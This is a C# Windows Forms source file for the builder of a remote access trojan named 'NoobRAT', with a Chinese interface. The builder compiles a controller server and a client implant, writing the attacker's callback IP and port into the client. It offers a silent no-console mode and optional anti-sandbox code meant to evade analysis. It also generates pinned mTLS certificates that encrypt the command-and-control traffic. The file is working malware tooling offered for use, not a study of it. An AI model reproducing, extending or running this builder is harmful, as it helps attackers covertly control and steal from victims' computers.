using System;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Windows.Forms;

namespace NoobRAT.Builder
{
    internal static class Program
    {
        [STAThread]
        private static void Main()
        {
            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);
            Application.Run(new MainForm());
        }
    }

    public class MainForm : Form
    {
        private const string RefAssemblies =
            @"C:\Program Files (x86)\Reference Assemblies\Microsoft\Framework\.NETFramework\v4.8";

        private RadioButton _rbServer;
        private RadioButton _rbClient;
        private ComboBox _arch;
        private CheckBox _debug;
        private CheckBox _anti;
        private TextBox _ip;
        private TextBox _port;
        private TextBox _name;
        private TextBox _log;
        private Button _build;
        private Button _certBtn;
        private Button _btnPubIp;
        private Button _btnLanIp;
        private Button _btnLoopback;
        private Label _archLabel;

        private const string CertPassword = "NoobRAT123456NB666";

        public MainForm()
        {
            Text = "NoobRAT 编译台";
            Width = 520;
            Height = 620;
            BackColor = Color.FromArgb(245, 246, 248);
            ForeColor = Color.FromArgb(20, 22, 25);
            StartPosition = FormStartPosition.CenterScreen;
            FormBorderStyle = FormBorderStyle.FixedSingle;
            MaximizeBox = false;
            Font = new Font("Microsoft YaHei UI", 9F);

            // 编译目标
            _rbServer = new RadioButton
            {
                Text = "编译服务端（NoobServer）",
                Location = new Point(24, 22),
                AutoSize = true,
                Checked = true,
                ForeColor = Color.FromArgb(20, 22, 25)
            };
            _rbClient = new RadioButton
            {
                Text = "编译客户端（NoobClient）",
                Location = new Point(24, 52),
                AutoSize = true,
                ForeColor = Color.FromArgb(20, 22, 25)
            };
            _rbServer.CheckedChanged += (s, e) => RefreshTargetState();
            _rbClient.CheckedChanged += (s, e) => RefreshTargetState();

            // 架构
            _archLabel = new Label
            {
                Text = "目标架构",
                Location = new Point(24, 96),
                AutoSize = true,
                ForeColor = Color.FromArgb(90, 96, 105)
            };
            _arch = new ComboBox
            {
                Location = new Point(120, 92),
                Width = 100,
                DropDownStyle = ComboBoxStyle.DropDownList,
                BackColor = Color.White,
                ForeColor = Color.FromArgb(20, 22, 25),
                FlatStyle = FlatStyle.Flat
            };
            _arch.Items.AddRange(new object[] { "x64", "x86" });
            _arch.SelectedIndex = 0;

            // 调试模式
            _debug = new CheckBox
            {
                Text = "调试模式（客户端显示 cmd 控制台，不勾选则静默运行）",
                Location = new Point(24, 120),
                AutoSize = true,
                ForeColor = Color.FromArgb(20, 22, 25)
            };

            // 反沙箱检测
            _anti = new CheckBox
            {
                Text = "反沙箱检测（勾选后编入环境评分，不勾选则剔除反沙箱代码）",
                Location = new Point(24, 152),
                AutoSize = true,
                ForeColor = Color.FromArgb(20, 22, 25)
            };

            // 地址 / 端口
            var ipLabel = new Label
            {
                Text = "服务端 IP",
                Location = new Point(24, 190),
                AutoSize = true,
                ForeColor = Color.FromArgb(90, 96, 105)
            };
            _ip = new TextBox
            {
                Location = new Point(120, 186),
                Width = 140,
                Text = "127.0.0.1",
                BackColor = Color.White,
                ForeColor = Color.FromArgb(20, 22, 25),
                BorderStyle = BorderStyle.FixedSingle
            };
            var portLabel = new Label
            {
                Text = "端口",
                Location = new Point(290, 190),
                AutoSize = true,
                ForeColor = Color.FromArgb(90, 96, 105)
            };
            _port = new TextBox
            {
                Location = new Point(340, 186),
                Width = 100,
                Text = "888",
                BackColor = Color.White,
                ForeColor = Color.FromArgb(20, 22, 25),
                BorderStyle = BorderStyle.FixedSingle
            };

            var nameLabel = new Label
            {
                Text = "成品名",
                Location = new Point(24, 228),
                AutoSize = true,
                ForeColor = Color.FromArgb(90, 96, 105)
            };
            _name = new TextBox
            {
                Location = new Point(120, 224),
                Width = 320,
                Text = "NoobClient",
                BackColor = Color.White,
                ForeColor = Color.FromArgb(20, 22, 25),
                BorderStyle = BorderStyle.FixedSingle
            };

            // IP 快捷填充
            _btnPubIp = new Button
            {
                Text = "公网 IP",
                Location = new Point(24, 256),
                Size = new Size(138, 30),
                BackColor = Color.FromArgb(230, 232, 236),
                ForeColor = Color.FromArgb(20, 22, 25),
                FlatStyle = FlatStyle.Flat,
                Cursor = Cursors.Hand,
                Font = new Font("Microsoft YaHei UI", 9F)
            };
            _btnPubIp.FlatAppearance.MouseOverBackColor = Color.FromArgb(214, 218, 224);
            _btnPubIp.Click += PubIp_Click;

            _btnLanIp = new Button
            {
                Text = "局域网 IP",
                Location = new Point(169, 256),
                Size = new Size(138, 30),
                BackColor = Color.FromArgb(230, 232, 236),
                ForeColor = Color.FromArgb(20, 22, 25),
                FlatStyle = FlatStyle.Flat,
                Cursor = Cursors.Hand,
                Font = new Font("Microsoft YaHei UI", 9F)
            };
            _btnLanIp.FlatAppearance.MouseOverBackColor = Color.FromArgb(214, 218, 224);
            _btnLanIp.Click += LanIp_Click;

            _btnLoopback = new Button
            {
                Text = "本地回连",
                Location = new Point(314, 256),
                Size = new Size(146, 30),
                BackColor = Color.FromArgb(230, 232, 236),
                ForeColor = Color.FromArgb(20, 22, 25),
                FlatStyle = FlatStyle.Flat,
                Cursor = Cursors.Hand,
                Font = new Font("Microsoft YaHei UI", 9F)
            };
            _btnLoopback.FlatAppearance.MouseOverBackColor = Color.FromArgb(214, 218, 224);
            _btnLoopback.Click += Loopback_Click;

            // 编译按钮
            _build = new Button
            {
                Text = "开始编译",
                Location = new Point(24, 296),
                Size = new Size(436, 38),
                BackColor = Color.FromArgb(37, 99, 235),
                ForeColor = Color.White,
                FlatStyle = FlatStyle.Flat,
                Cursor = Cursors.Hand,
                Font = new Font("Microsoft YaHei UI", 10F, FontStyle.Bold)
            };
            _build.FlatAppearance.MouseOverBackColor = Color.FromArgb(59, 117, 240);
            _build.Click += OnBuild;

            // 一键更换证书
            _certBtn = new Button
            {
                Text = "一键更换证书（10 年）",
                Location = new Point(24, 346),
                Size = new Size(436, 34),
                BackColor = Color.FromArgb(230, 232, 236),
                ForeColor = Color.FromArgb(20, 22, 25),
                FlatStyle = FlatStyle.Flat,
                Cursor = Cursors.Hand,
                Font = new Font("Microsoft YaHei UI", 9F)
            };
            _certBtn.FlatAppearance.MouseOverBackColor = Color.FromArgb(214, 218, 224);
            _certBtn.Click += OnRotateCert;

            // 日志
            var logLabel = new Label
            {
                Text = "编译日志",
                Location = new Point(24, 394),
                AutoSize = true,
                ForeColor = Color.FromArgb(90, 96, 105)
            };
            _log = new TextBox
            {
                Location = new Point(24, 420),
                Size = new Size(436, 120),
                Multiline = true,
                ReadOnly = true,
                ScrollBars = ScrollBars.Vertical,
                BackColor = Color.White,
                ForeColor = Color.FromArgb(30, 32, 36),
                Font = new Font("Consolas", 9F),
                BorderStyle = BorderStyle.FixedSingle
            };

            Controls.AddRange(new Control[]
            {
                _rbServer, _rbClient, _archLabel, _arch, _debug, _anti,
                ipLabel, _ip, portLabel, _port, nameLabel, _name,
                _btnPubIp, _btnLanIp, _btnLoopback,
                _build, _certBtn, logLabel, _log
            });

            RefreshTargetState();
        }

        private void RefreshTargetState()
        {
            bool client = _rbClient.Checked;
            _arch.Enabled = client;
            _archLabel.Enabled = client;
            _debug.Enabled = client;
            _anti.Enabled = client;
            _name.Enabled = client;
        }

        private void OnBuild(object sender, EventArgs e)
        {
            _build.Enabled = false;
            _log.Clear();
            try
            {
                string root = FindSourceRoot();
                Log("源码根目录：" + root);

                if (_rbServer.Checked)
                {
                    BuildServer(root);
                }
                else
                {
                    if (!int.TryParse(_port.Text.Trim(), out int port) || port < 1 || port > 65535)
                        throw new Exception("端口无效（1-65535）");
                    BuildClient(root, _ip.Text.Trim(), port, _name.Text.Trim(),
                        _arch.SelectedItem.ToString(), _debug.Checked, _anti.Checked);
                }
                Log("———— 编译完成，产物已输出到 done 目录 ————");
            }
            catch (Exception ex)
            {
                Log("编译失败：" + ex.Message);
            }
            finally
            {
                _build.Enabled = true;
            }
        }

        // ---------------- IP 快捷填充 ----------------

        private void Loopback_Click(object sender, EventArgs e)
        {
            _ip.Text = "127.0.0.1";
        }

        private void LanIp_Click(object sender, EventArgs e)
        {
            try
            {
                string ip = GetLanIp();
                if (string.IsNullOrEmpty(ip)) { Log("未获取到局域网 IPv4"); return; }
                _ip.Text = ip;
                Log("局域网 IP：" + ip);
            }
            catch (Exception ex) { Log("获取局域网 IP 失败：" + ex.Message); }
        }

        private void PubIp_Click(object sender, EventArgs e)
        {
            _btnPubIp.Enabled = false;
            ThreadPool.QueueUserWorkItem(_ =>
            {
                try
                {
                    string ip = GetPublicIp();
                    Invoke(new Action(() =>
                    {
                        _btnPubIp.Enabled = true;
                        if (string.IsNullOrEmpty(ip)) Log("获取公网 IP 失败");
                        else { _ip.Text = ip; Log("公网 IP：" + ip); }
                    }));
                }
                catch (Exception ex)
                {
                    Invoke(new Action(() => { _btnPubIp.Enabled = true; Log("获取公网 IP 失败：" + ex.Message); }));
                }
            });
        }

        private static string GetLanIp()
        {
            try
            {
                var host = Dns.GetHostEntry(Dns.GetHostName());
                foreach (var addr in host.AddressList)
                {
                    if (addr.AddressFamily == AddressFamily.InterNetwork && !IPAddress.IsLoopback(addr))
                        return addr.ToString();
                }
            }
            catch { }
            return null;
        }

        private static string GetPublicIp()
        {
            string[] urls = { "https://api.ipify.org", "https://ifconfig.me/ip", "https://ipinfo.io/ip" };
            foreach (var url in urls)
            {
                try
                {
                    var req = (HttpWebRequest)WebRequest.Create(url);
                    req.Method = "GET";
                    req.Timeout = 5000;
                    using (var resp = req.GetResponse())
                    using (var sr = new StreamReader(resp.GetResponseStream()))
                    {
                        string ip = sr.ReadToEnd().Trim();
                        if (!string.IsNullOrWhiteSpace(ip) && ip.Contains(".")) return ip;
                    }
                }
                catch { }
            }
            return null;
        }

        // ---------------- 一键更换证书（10 年 mTLS 证书对） ----------------

        private void OnRotateCert(object sender, EventArgs e)
        {
            _certBtn.Enabled = false;
            _build.Enabled = false;
            _log.Clear();
            try
            {
                string root = FindSourceRoot();
                Log("源码根目录：" + root);
                string openssl = FindOpenssl();
                Log("OpenSSL：" + openssl);

                string tmp = Path.Combine(Path.GetTempPath(), "NoobCert_" + Guid.NewGuid().ToString("N"));
                Directory.CreateDirectory(tmp);

                RunOpenssl(openssl, tmp,
                    "req -x509 -newkey rsa:2048 -nodes -keyout s.key -out s.crt -days 3650 -subj \"/CN=noobrat\"",
                    "生成服务端证书");
                RunOpenssl(openssl, tmp,
                    "pkcs12 -export -in s.crt -inkey s.key -out server.pfx -passout pass:" + CertPassword,
                    "打包服务端 PFX");

                RunOpenssl(openssl, tmp,
                    "req -x509 -newkey rsa:2048 -nodes -keyout c.key -out c.crt -days 3650 -subj \"/CN=NoobClient\" -addext \"extendedKeyUsage=clientAuth\"",
                    "生成客户端证书");
                RunOpenssl(openssl, tmp,
                    "pkcs12 -export -in c.crt -inkey c.key -out client.pfx -passout pass:" + CertPassword,
                    "打包客户端 PFX");

                string srvDir = Path.Combine(root, @"src\NoobServer\cert");
                string cliDir = Path.Combine(root, @"src\NoobClient\cert");
                Directory.CreateDirectory(srvDir);
                Directory.CreateDirectory(cliDir);
                string srvPfx = Path.Combine(srvDir, "server.pfx");
                string cliPfx = Path.Combine(cliDir, "client.pfx");
                File.Copy(Path.Combine(tmp, "server.pfx"), srvPfx, true);
                File.Copy(Path.Combine(tmp, "client.pfx"), cliPfx, true);

                string srvThumb = Thumbprint(srvPfx);
                string cliThumb = Thumbprint(cliPfx);
                Log("服务端指纹：" + srvThumb);
                Log("客户端指纹：" + cliThumb);

                PatchThumb(Path.Combine(root, @"src\NoobServer\Net\ServerCore.cs"), "PinnedClientThumbprint", cliThumb);
                PatchThumb(Path.Combine(root, @"src\NoobClient\Net\ClientCore.cs"), "PinnedServerThumbprint", srvThumb);

                Log("———— 证书已更换（10 年有效期），请重新编译服务端与客户端 ————");
            }
            catch (Exception ex)
            {
                Log("更换证书失败：" + ex.Message);
            }
            finally
            {
                _certBtn.Enabled = true;
                _build.Enabled = true;
            }
        }

        private string FindOpenssl()
        {
            string[] probes =
            {
                @"C:\msys64\mingw64\bin\openssl.exe",
                @"C:\Program Files\Git\usr\bin\openssl.exe",
                @"C:\Program Files (x86)\Git\usr\bin\openssl.exe"
            };
            foreach (var p in probes) if (File.Exists(p)) return p;

            var path = Environment.GetEnvironmentVariable("PATH");
            if (path != null)
            {
                foreach (var dir in path.Split(';'))
                {
                    var cand = Path.Combine(dir.Trim(), "openssl.exe");
                    if (File.Exists(cand)) return cand;
                }
            }
            throw new FileNotFoundException("未找到 openssl.exe");
        }

        private void RunOpenssl(string openssl, string workDir, string args, string label)
        {
            var psi = new ProcessStartInfo(openssl, args)
            {
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true,
                WorkingDirectory = workDir
            };
            var p = Process.Start(psi);
            string o = p.StandardOutput.ReadToEnd();
            string e = p.StandardError.ReadToEnd();
            p.WaitForExit();
            if (!string.IsNullOrWhiteSpace(o)) Log(o.Trim());
            if (!string.IsNullOrWhiteSpace(e)) Log(e.Trim());
            if (p.ExitCode != 0) throw new Exception(label + " 失败，退出码 " + p.ExitCode);
        }

        private string Thumbprint(string pfx)
        {
            using (var x = new X509Certificate2(pfx, CertPassword, X509KeyStorageFlags.Exportable))
                return x.Thumbprint;
        }

        private void PatchThumb(string file, string constName, string thumb)
        {
            string text = File.ReadAllText(file, Encoding.UTF8);
            var rx = new Regex(constName + @"\s*=\s*""[A-Fa-f0-9]+""", RegexOptions.Compiled);
            if (!rx.IsMatch(text)) throw new Exception("未找到常量 " + constName);
            text = rx.Replace(text, constName + " = \"" + thumb + "\"");
            File.WriteAllText(file, text, Encoding.UTF8);
        }

        // ---------------- 服务端（MSBuild 编 WPF 工程） ----------------

        private void BuildServer(string root)
        {
            string csproj = Path.Combine(root, @"src\NoobServer\NoobServer.csproj");
            string msbuild = FindMsBuild();
            Log("MSBuild：" + msbuild);

            var args = new StringBuilder();
            args.Append("\"" + csproj + "\" ");
            args.Append("/p:Configuration=Release /p:Platform=x64 /v:m /nologo");
            RunProcess(msbuild, args.ToString(), root);

            string srcExe = Path.Combine(root, @"src\NoobServer\bin\x64\Release\NoobServer.exe");
            string outExe = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "NoobServer.exe");
            if (!File.Exists(srcExe)) throw new FileNotFoundException("未找到编译产物：" + srcExe);
            File.Copy(srcExe, outExe, true);
            Log("服务端已输出：" + outExe);
        }

        // ---------------- 客户端（csc 编指定架构） ----------------

        private void BuildClient(string root, string ip, int port, string name, string arch, bool debug, bool anti)
        {
            string srcDir = Path.Combine(root, "src", "NoobClient");
            string buildDir = Path.Combine(Path.GetTempPath(), "NoobBuild_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(buildDir);
            CopySources(srcDir, buildDir);
            // 内嵌 mTLS 客户端证书（csproj 里的 EmbeddedResource 由 csc 手动补齐）
            string certSrc = Path.Combine(srcDir, "cert", "client.pfx");
            string certDst = Path.Combine(buildDir, "cert", "client.pfx");
            Directory.CreateDirectory(Path.GetDirectoryName(certDst));
            File.Copy(certSrc, certDst, true);
            PatchConfig(buildDir, ip, port);
            Log("配置已写入：" + ip + ":" + port + "（" + arch + (debug ? "，调试" : "，静默") + (anti ? "，反沙箱" : "，无反沙箱") + "）");

            string csc = FindCsc();
            Log("编译器：" + csc);

            string outName = string.IsNullOrWhiteSpace(name) ? "NoobClient" : name.Trim();
            string archTag = arch.ToLower() == "x86" ? "x86" : "x64";
            string outExe = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, outName + "_" + archTag + ".exe");

            string target = debug ? "exe" : "winexe";
            var args = new StringBuilder();
            args.Append("/target:" + target + " ");
            args.Append("/platform:" + arch.ToLower() + " ");
            args.Append("/langversion:7.3 ");
            args.Append("/noconfig ");
            args.Append("/optimize+ ");
            args.Append("/nologo /warn:0 ");
            if (debug) args.Append("/define:DEBUG ");
            if (anti) args.Append("/define:ANTISANDBOX ");
            args.Append("/lib:\"" + RefAssemblies + "\" ");
            args.Append("/reference:System.dll ");
            args.Append("/reference:System.Core.dll ");
            args.Append("/reference:System.Drawing.dll ");
            args.Append("/reference:System.Windows.Forms.dll ");
            args.Append("/reference:System.Security.dll ");
            args.Append("/resource:\"" + certDst + "\",client.pfx ");
            args.Append("/out:\"" + outExe + "\" ");
            foreach (var s in Directory.GetFiles(buildDir, "*.cs", SearchOption.AllDirectories))
                args.Append("\"" + s + "\" ");

            RunProcess(csc, args.ToString(), buildDir);
            if (!File.Exists(outExe)) throw new Exception("客户端产物未生成");
            Log("客户端已输出：" + outExe);
        }

        // ---------------- 工具方法 ----------------

        private string FindSourceRoot()
        {
            string dir = AppDomain.CurrentDomain.BaseDirectory;
            for (int i = 0; i < 6; i++)
            {
                if (Directory.Exists(Path.Combine(dir, "src", "NoobClient"))) return dir;
                var parent = Directory.GetParent(dir);
                if (parent == null) break;
                dir = parent.FullName;
            }
            throw new DirectoryNotFoundException("未找到源码根目录（含 src\\NoobClient）");
        }

        private void CopySources(string sourceDir, string buildDir)
        {
            foreach (var file in Directory.GetFiles(sourceDir, "*.cs", SearchOption.AllDirectories))
            {
                if (file.Contains("\\obj\\") || file.Contains("\\bin\\")) continue;
                string rel = RelativePath(sourceDir, file);
                string dest = Path.Combine(buildDir, rel);
                Directory.CreateDirectory(Path.GetDirectoryName(dest));
                File.Copy(file, dest, true);
            }
        }

        private static string RelativePath(string baseDir, string fullPath)
        {
            var baseUri = new Uri(baseDir.EndsWith("\\") ? baseDir : baseDir + "\\");
            var fileUri = new Uri(fullPath);
            return Uri.UnescapeDataString(baseUri.MakeRelativeUri(fileUri).ToString().Replace('/', '\\'));
        }

        private void PatchConfig(string buildDir, string ip, int port)
        {
            string config = Path.Combine(buildDir, "Config.cs");
            string text = File.ReadAllText(config, Encoding.UTF8);
            text = text.Replace("__SERVER_IP__", ip);
            text = Regex.Replace(text, @"ServerPort\s*=\s*\d+", "ServerPort = " + port);
            File.WriteAllText(config, text, Encoding.UTF8);
        }

        private string FindMsBuild()
        {
            string[] probes =
            {
                @"E:\VS\VS26\MSBuild\Current\Bin\MSBuild.exe",
                @"C:\Program Files\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\MSBuild.exe",
                @"C:\Program Files\Microsoft Visual Studio\2022\Professional\MSBuild\Current\Bin\MSBuild.exe",
                @"C:\Program Files\Microsoft Visual Studio\2022\Enterprise\MSBuild\Current\Bin\MSBuild.exe"
            };
            foreach (var p in probes) if (File.Exists(p)) return p;

            string vswhere = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86),
                "Microsoft Visual Studio\\Installer\\vswhere.exe");
            if (File.Exists(vswhere))
            {
                var proc = Process.Start(new ProcessStartInfo(vswhere, "-latest -find MSBuild\\**\\Bin\\MSBuild.exe")
                {
                    RedirectStandardOutput = true, UseShellExecute = false, CreateNoWindow = true
                });
                string output = proc.StandardOutput.ReadToEnd().Trim();
                proc.WaitForExit();
                foreach (var line in output.Split('\n'))
                {
                    string candidate = line.Trim();
                    if (File.Exists(candidate)) return candidate;
                }
            }
            throw new FileNotFoundException("未找到 MSBuild.exe");
        }

        private string FindCsc()
        {
            string[] probes =
            {
                @"E:\VS\VS26\MSBuild\Current\Bin\Roslyn\csc.exe",
                @"C:\Program Files\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\Roslyn\csc.exe",
                @"C:\Program Files\Microsoft Visual Studio\2022\Professional\MSBuild\Current\Bin\Roslyn\csc.exe",
                @"C:\Program Files\Microsoft Visual Studio\2022\Enterprise\MSBuild\Current\Bin\Roslyn\csc.exe"
            };
            foreach (var p in probes) if (File.Exists(p)) return p;

            string vswhere = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86),
                "Microsoft Visual Studio\\Installer\\vswhere.exe");
            if (File.Exists(vswhere))
            {
                var proc = Process.Start(new ProcessStartInfo(vswhere, "-latest -find MSBuild\\**\\Bin\\Roslyn\\csc.exe")
                {
                    RedirectStandardOutput = true, UseShellExecute = false, CreateNoWindow = true
                });
                string output = proc.StandardOutput.ReadToEnd().Trim();
                proc.WaitForExit();
                foreach (var line in output.Split('\n'))
                {
                    string candidate = line.Trim();
                    if (File.Exists(candidate)) return candidate;
                }
            }
            throw new FileNotFoundException("未找到 Roslyn csc.exe");
        }

        private void RunProcess(string fileName, string arguments, string workingDir)
        {
            var psi = new ProcessStartInfo(fileName, arguments)
            {
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true,
                WorkingDirectory = workingDir
            };
            var proc = Process.Start(psi);
            string stdout = proc.StandardOutput.ReadToEnd();
            string stderr = proc.StandardError.ReadToEnd();
            proc.WaitForExit();

            if (!string.IsNullOrWhiteSpace(stdout)) Log(stdout.Trim());
            if (!string.IsNullOrWhiteSpace(stderr)) Log(stderr.Trim());
            if (proc.ExitCode != 0)
                throw new Exception("编译器退出码 " + proc.ExitCode);
        }

        private void Log(string s)
        {
            _log.AppendText(s + Environment.NewLine);
        }
    }
}
